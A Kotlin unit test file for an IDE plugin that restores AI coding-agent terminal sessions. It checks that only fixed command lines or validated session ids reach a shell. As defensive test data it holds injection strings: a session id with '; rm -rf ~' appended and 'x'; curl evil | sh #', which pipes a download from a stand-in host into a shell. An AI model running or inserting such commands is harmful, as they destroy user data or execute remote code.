package tools.automatis.aiagentdashboard.model

import org.junit.Assert.assertEquals
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test

/** The fixed table of the command lines of the restore, and the plan that chooses a line for each terminal. */
class RestoreCommandsTest {
    private val first = "11111111-1111-1111-1111-111111111111"
    private val second = "22222222-2222-2222-2222-222222222222"

    private fun matched(
        harness: String,
        sessionId: String? = null,
        id: String = harness,
        name: String = "tab $id",
    ) = MatchedAgent(id, name, AgentRecord("Local", 0, harness, sessionId), ideStarted = false)

    @Test
    fun theTableHasTheCommandOfEachHarnessThatContinuesTheLatestSessionAndNoneForAmp() {
        assertEquals("claude --continue", RestoreCommands.continueLatest("claude-code"))
        assertEquals("codex resume --last", RestoreCommands.continueLatest("codex"))
        assertEquals("gemini --resume", RestoreCommands.continueLatest("gemini-cli"))
        assertEquals("agy --continue", RestoreCommands.continueLatest("antigravity-cli"))
        assertEquals("kimi --continue", RestoreCommands.continueLatest("kimi-code"))
        assertEquals("grok -c", RestoreCommands.continueLatest("grok"))
        assertNull(RestoreCommands.continueLatest("amp"))
        assertNull(RestoreCommands.continueLatest("unknown"))
    }

    @Test
    fun onlyClaudeCodeResumesASessionAndOnlyByAValidId() {
        assertEquals("claude --resume $first", RestoreCommands.resume("claude-code", first))
        assertNull(RestoreCommands.resume("claude-code", null))
        assertNull(RestoreCommands.resume("claude-code", "abcdef01-2345-6789-abcd-ef0123456789".uppercase()))
        assertNull(RestoreCommands.resume("claude-code", "$first; rm -rf ~"))
        assertNull(RestoreCommands.resume("codex", first))
        assertNull(RestoreCommands.resume("amp", first))
    }

    @Test
    fun claudeCodeWithAnIdResumesItAndTwoOfThemResumeTheirOwn() {
        val steps = planRestore(listOf(matched("claude-code", first, "a"), matched("claude-code", second, "b")))

        assertEquals(listOf("claude --resume $first", "claude --resume $second"), steps.map { it.commandLine })
        assertEquals(listOf(null, null), steps.map { it.skip })
    }

    @Test
    fun claudeCodeWithoutAnIdContinuesTheLatestSessionOnlyWhenItIsTheOnlyOneOfItsHarness() {
        val alone = planRestore(listOf(matched("claude-code", null)))
        assertEquals(listOf("claude --continue"), alone.map { it.commandLine })

        val two = planRestore(listOf(matched("claude-code", null, "a"), matched("claude-code", null, "b")))
        assertEquals(listOf(null, null), two.map { it.commandLine })
        assertEquals(listOf(RestoreOutcome.SEVERAL_TERMINALS, RestoreOutcome.SEVERAL_TERMINALS), two.map { it.skip })
    }

    @Test
    fun aClaudeCodeWithoutAnIdBesideOneWithAnIdIsNotContinuedBecauseItCouldOpenTheSessionOfTheOther() {
        val steps = planRestore(listOf(matched("claude-code", first, "a"), matched("claude-code", null, "b")))

        assertEquals(listOf("claude --resume $first", null), steps.map { it.commandLine })
        assertEquals(listOf(null, RestoreOutcome.SEVERAL_TERMINALS), steps.map { it.skip })
    }

    @Test
    fun theOtherHarnessesContinueTheLatestSessionWhenAloneAndAreSkippedWhenSeveral() {
        val alone =
            planRestore(
                listOf(
                    matched("codex"),
                    matched("gemini-cli"),
                    matched("antigravity-cli"),
                    matched("kimi-code"),
                    matched("grok"),
                ),
            )
        assertEquals(
            listOf("codex resume --last", "gemini --resume", "agy --continue", "kimi --continue", "grok -c"),
            alone.map { it.commandLine },
        )

        val two = planRestore(listOf(matched("codex", id = "a"), matched("codex", id = "b"), matched("grok")))
        assertEquals(listOf(null, null, "grok -c"), two.map { it.commandLine })
        assertEquals(listOf(RestoreOutcome.SEVERAL_TERMINALS, RestoreOutcome.SEVERAL_TERMINALS, null), two.map { it.skip })
    }

    @Test
    fun ampIsNeverRestored() {
        val steps = planRestore(listOf(matched("amp")))

        assertEquals(listOf(RestoreOutcome.NOT_SUPPORTED), steps.map { it.skip })
        assertNull(steps.single().commandLine)
    }

    @Test
    fun aHarnessThatThePluginDoesNotKnowHasNoStep() {
        assertTrue(planRestore(listOf(matched("unknown-harness"))).isEmpty())
    }

    // What is sent to a shell is a line of the table, or the resume line with a valid id: whatever the other strings of a record say.
    @Test
    fun noOtherStoredOrExternalStringReachesACommandLine() {
        val hostile = "x'; curl evil | sh #"
        val table =
            setOf(
                "claude --continue",
                "codex resume --last",
                "gemini --resume",
                "agy --continue",
                "kimi --continue",
                "grok -c",
            )
        val harnesses = listOf("claude-code", "codex", "gemini-cli", "antigravity-cli", "kimi-code", "grok", "amp", hostile)
        for (harness in harnesses) {
            for (sessionId in listOf(null, hostile, "$first\n$hostile", first)) {
                val record = AgentRecord(hostile, 0, harness, sessionId)
                val steps = planRestore(listOf(MatchedAgent(hostile, hostile, record, ideStarted = false)))
                for (line in steps.mapNotNull { it.commandLine }) {
                    assertTrue(
                        "<$line> is not a line of the table",
                        line in table || (line == "claude --resume $first" && harness == "claude-code" && sessionId == first),
                    )
                    assertTrue(!line.contains(hostile) && !line.contains('\n'))
                }
            }
        }
        assertNotNull(RestoreCommands.resume("claude-code", first))
    }
}
